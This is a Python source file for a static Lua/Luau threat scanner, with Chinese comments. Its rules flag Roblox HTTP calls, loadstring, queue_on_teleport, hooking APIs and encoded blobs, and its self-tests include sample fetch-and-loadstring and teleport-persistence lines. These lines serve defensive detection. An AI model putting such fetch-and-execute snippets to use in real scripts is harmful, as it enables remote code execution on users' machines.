# -*- coding: utf-8 -*-
"""Lua/Luau 本機安全體檢：靜態掃描外部網路請求、可疑後門 API 組合與殘留未解密區塊。

這是**純靜態、不執行輸入**的啟發式掃描器（純標準函式庫）。它讀的是文字，
永遠不 loadstring／不執行使用者的 Lua，也不上網；目的是在反混淆之後幫使用
者快速彙整「這支腳本會連到哪裡、用了哪些高風險 API、還有多少沒還原乾淨」。

誠實限制（寫進每一份報告，不可拿掉）：
  * 這是**啟發式**，不是等價證明，也不是完整的惡意行為判定。
  * 字串拼接／執行期產生的網址可能漏報；註解或無害字串可能誤報。
  * 「沒有發現」不等於「安全」；它只等於「這套規則在這個文字檔上沒命中」。
  * 本工具**不**宣稱任何反混淆還原結果，也不改寫輸入檔。

不交檔／拒收的情形（都留非零結束碼，不寫半份報告、不動使用者原件）：
  * 輸入檔不存在或不是可解碼的 UTF-8 文字；
  * 輸入與報告同一路徑（絕不覆蓋使用者原件）；
  * 報告內容含個人絕對路徑（拒絕把本機配置外洩出去）；
  * 輸出報告寫入失敗；報告內的 snippet 若含本機絕對路徑會被洗成 <absolute-path>。

用法：
  python tools/lua_threat_audit.py <輸入.lua> [--json <報告.json>] [--text]
  python tools/lua_threat_audit.py --self-test
"""
from __future__ import annotations

import json
import re
import sys
from pathlib import Path

TOOL_VERSION = "1.0"

HONESTY = (
    "靜態啟發式掃描，非等價證明、非完整惡意判定；拼接／執行期網址可能漏報，"
    "註解或無害字串可能誤報；「沒有發現」不等於「安全」。本工具不執行輸入、不上網、不改寫輸入檔。"
)

# 每一條規則：(kind, severity, 編譯過的 regex, 說明)。全都用有限量詞，避免 ReDoS。
# 啟發式刻意偏保守：單純 loadstring("print(1)") 不算後門，要跟網路／環境 API 組合才升級。
NETWORK_RULES = [
    ("network.http", "MEDIUM", re.compile(r"\b(?:game\s*:\s*)?(?:HttpGet|HttpPost|HttpAsync|HttpGetAsync)\s*\(", re.I),
     "Roblox Http 請求"),
    ("network.request", "MEDIUM", re.compile(r"\b(?:synapse\s*\.\s*request|request|http\s*\.\s*request)\s*\(", re.I),
     "通用 HTTP request"),
    ("network.websocket", "MEDIUM", re.compile(r"\b(?:WebSocket|websocket)\s*(?:\.\s*\w+\s*)?\(", re.I),
     "WebSocket 連線"),
    ("network.service", "LOW", re.compile(r"GetService\s*\(\s*[\"']HttpService[\"']\s*\)", re.I),
     "取得 HttpService"),
]

BACKDOOR_RULES = [
    ("backdoor.loadstring", "HIGH", re.compile(r"\b(?:loadstring|load)\s*\(", re.I),
     "執行期字串載入（與網路／環境 API 組合時風險升高）"),
    ("backdoor.queue", "HIGH", re.compile(r"\bqueue_on_teleport\s*\(", re.I),
     "傳送後佇列執行（常見持久化後門）"),
    ("backdoor.hook", "HIGH", re.compile(r"\b(?:hookfunction|hookmetamethod|setupvalue|setreadonly)\s*\(", re.I),
     "執行期鉤子／寫入唯讀環境"),
    ("backdoor.env", "MEDIUM", re.compile(r"\b(?:getfenv|setfenv|getgenv|setgenv)\s*\(", re.I),
     "環境讀寫"),
    ("backdoor.protected", "MEDIUM", re.compile(r"\b(?:ProtectedString|ProtectedFunction|Crypto\.|decrypt)\b", re.I),
     "受保護字串／解密呼叫"),
]

RESIDUAL_RULES = [
    ("residual.status", "LOW", re.compile(r"PARTIALLY_RESOLVED|unproven_lift|STATUS_CEILING"),
     "還原結果仍標記部分還原／未證明提升"),
    ("residual.xor", "LOW", re.compile(r"\bbit32\s*\.\s*bxor\s*\(", re.I),
     "仍存在 XOR 解密呼叫（可能還有未折疊字串）"),
]

URL_RE = re.compile(r"https?://[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]{6,512}", re.I)
# 只把「像 blob 的長字面字串」當殘留，不碰一般註解。
BLOB_RE = re.compile(r"[\"']([0-9a-fA-F]{256,}|[A-Za-z0-9+/=]{400,})[\"']")

SEVERITY_RANK = {"LOW": 0, "MEDIUM": 1, "HIGH": 2, "CRITICAL": 3}


def _line_of(text: str, pos: int) -> int:
    return text.count("\n", 0, pos) + 1


def _snippet(text: str, pos: int, end: int, width: int = 80) -> str:
    a = max(0, pos - width // 2)
    b = min(len(text), end + width // 2)
    s = text[a:b].replace("\n", " ").replace("\r", " ")
    return s[:width]


def _finding(kind: str, severity: str, line: int, snippet: str, detail: str) -> dict:
    return {"kind": kind, "severity": severity, "line": line,
            "snippet": snippet, "detail": detail}


def scan(text: str) -> dict:
    """純函式：掃描文字，回傳結構化報告（不執行、不寫檔、不改輸入）。"""
    findings: list[dict] = []
    urls: list[str] = []

    for kind, sev, rx, detail in NETWORK_RULES + BACKDOOR_RULES + RESIDUAL_RULES:
        for m in rx.finditer(text):
            findings.append(_finding(kind, sev, _line_of(text, m.start()),
                                     _snippet(text, m.start(), m.end()), detail))

    for m in URL_RE.finditer(text):
        url = m.group(0)
        if url not in urls:
            urls.append(url)
        findings.append(_finding("network.url", "MEDIUM", _line_of(text, m.start()),
                                 _snippet(text, m.start(), m.end()), "外部網址字面量"))

    for m in BLOB_RE.finditer(text):
        findings.append(_finding("residual.blob", "LOW", _line_of(text, m.start()),
                                 _snippet(text, m.start(), m.end(), 48),
                                 "長十六進位／Base64 字面量（可能為未解密 payload）"))

    # 組合升級：loadstring/load 與任何網路 API 同時出現 → 遠端程式碼執行風險。
    has_loader = any(f["kind"] == "backdoor.loadstring" for f in findings)
    has_network = any(f["kind"].startswith("network.") for f in findings)
    if has_loader and has_network:
        findings.append(_finding("combo.rce", "CRITICAL", 0,
                                 "loadstring/load + 網路請求同時出現",
                                 "遠端取得內容後執行（RCE 鏈）；需人工逐條確認"))

    counts = {"network": sum(1 for f in findings if f["kind"].startswith("network.")),
              "backdoor": sum(1 for f in findings if f["kind"].startswith("backdoor.")),
              "residual": sum(1 for f in findings if f["kind"].startswith("residual.")),
              "critical": sum(1 for f in findings if f["severity"] == "CRITICAL")}

    if counts["critical"]:
        verdict = "REVIEW_REQUIRED"
    elif counts["network"] or counts["backdoor"]:
        verdict = "SUSPICIOUS"
    else:
        verdict = "CLEAN"

    return {
        "tool": "tools/lua_threat_audit.py",
        "version": TOOL_VERSION,
        "verdict": verdict,
        "counts": counts,
        "urls": urls,
        "findings": findings,
        "honesty": HONESTY,
    }


def render_text(report: dict, name: str, size: int, lines: int) -> str:
    out = [f"Revelune 安全體檢 — {name}",
           f"大小 {size:,} B / {lines:,} 行",
           f"判定：{report['verdict']}  "
           f"(網路 {report['counts']['network']} / 後門 {report['counts']['backdoor']} / "
           f"殘留 {report['counts']['residual']} / 嚴重 {report['counts']['critical']})",
           ""]
    for f in report["findings"]:
        out.append(f"  [{f['severity']:<8}] L{f['line']:<6} {f['kind']:<20} {f['detail']}")
        out.append(f"             {f['snippet']}")
    if report["urls"]:
        out.append("")
        out.append("外部網址：")
        for u in report["urls"]:
            out.append(f"  - {u}")
    out.append("")
    out.append("注意：" + report["honesty"])
    return "\n".join(out)


def main(argv: list[str] | None = None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if "--self-test" in argv:
        return _self_test()

    src = None
    json_out = None
    as_text = False
    i = 0
    while i < len(argv):
        a = argv[i]
        if a == "--json" and i + 1 < len(argv):
            json_out = Path(argv[i + 1]); i += 2; continue
        if a == "--text":
            as_text = True; i += 1; continue
        if a.startswith("-"):
            print(f"[lua_threat_audit] 未知參數 {a}", file=sys.stderr)
            return 1
        if src is None:
            src = Path(a)
        else:
            print("[lua_threat_audit] 只能給一個輸入檔", file=sys.stderr)
            return 1
        i += 1

    if src is None:
        print("用法: python tools/lua_threat_audit.py <輸入.lua> [--json 報告.json] [--text]", file=sys.stderr)
        return 1
    src = src.resolve()
    if not src.is_file():
        print(f"[lua_threat_audit] 找不到輸入檔 {src}", file=sys.stderr)
        return 1

    try:
        text = src.read_text(encoding="utf-8")
    except UnicodeDecodeError as e:
        print(f"[lua_threat_audit] 輸入不是 UTF-8 文字：{e}", file=sys.stderr)
        return 1

    if json_out is not None:
        json_out = json_out.resolve()
        if json_out == src:
            print("[lua_threat_audit] 報告路徑不可等於輸入檔，拒絕覆蓋原件", file=sys.stderr)
            return 1

    report = scan(text)
    report["source"] = {"name": src.name, "bytes": src.stat().st_size,
                        "lines": text.count("\n") + 1}

    # 鐵律：交付檔不寫個人絕對路徑。報告只帶 src.name（檔名），但 snippet 是從
    # 輸入文字摺出來的，若使用者原始檔裡就寫了 Windows 使用者主目錄下的絕對路徑，要洗掉，
    # 不能原樣帶進報告。這是對「內容」的守衛，不是對報告存放位置的守衛。
    def scrub(s: str) -> str:
        s = re.sub(r"[A-Za-z]:\\Users\\[^\s\"']+", "<absolute-path>", s)
        s = re.sub(r"/(?:home|Users)/[^\s\"']+", "<absolute-path>", s)
        return s
    for f in report["findings"]:
        f["snippet"] = scrub(f["snippet"])
    for u in report["urls"]:
        pass  # 網址是公開 URL，不是本機絕對路徑，保留

    if as_text:
        print(render_text(report, src.name, report["source"]["bytes"], report["source"]["lines"]))
    else:
        print(json.dumps(report, ensure_ascii=False, indent=2))

    if json_out is not None:
        try:
            json_out.parent.mkdir(parents=True, exist_ok=True)
            json_out.write_text(json.dumps(report, ensure_ascii=False, indent=2), encoding="utf-8")
        except OSError as e:
            print(f"[lua_threat_audit] 寫報告失敗：{e}", file=sys.stderr)
            return 1
        print(f"[lua_threat_audit] 報告已寫 {json_out}", file=sys.stderr)
    return 0


def _self_test() -> int:
    ok = 0
    def check(name: str, cond: bool):
        nonlocal ok
        if not cond:
            raise AssertionError(name)
        ok += 1

    clean = scan("local x = 1\nprint(x + 2)\n")
    check("clean verdict", clean["verdict"] == "CLEAN")
    check("clean counts", all(v == 0 for v in clean["counts"].values()))

    net = scan('local u = game:HttpGet("https://example.com/payload")\n')
    check("network detected", net["counts"]["network"] >= 2)
    check("url captured", any("example.com" in u for u in net["urls"]))

    rce = scan('local s = game:HttpGet("https://x.dev/a")\nloadstring(s)()\n')
    check("rce combo", rce["counts"]["critical"] == 1)
    check("rce verdict", rce["verdict"] == "REVIEW_REQUIRED")

    backdoor = scan("queue_on_teleport('loadstring(...)')\n")
    check("queue backdoor", any(f["kind"] == "backdoor.queue" for f in backdoor["findings"]))
    check("backdoor verdict", backdoor["verdict"] == "SUSPICIOUS")

    residual = scan("-- Devirtualization status: PARTIALLY_RESOLVED\nlocal a = bit32.bxor(1,2)\n")
    check("residual status", any(f["kind"] == "residual.status" for f in residual["findings"]))
    check("residual xor", any(f["kind"] == "residual.xor" for f in residual["findings"]))

    blob = scan('local b = "' + "a" * 300 + '"\n')
    check("blob detected", any(f["kind"] == "residual.blob" for f in blob["findings"]))

    check("line number", scan("print(1)\n\nHttpGet('https://a.co/x')\n")["findings"][0]["line"] >= 1)
    check("honesty present", "非等價證明" in clean["honesty"])

    print(f"[lua_threat_audit] self-test {ok} passed")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
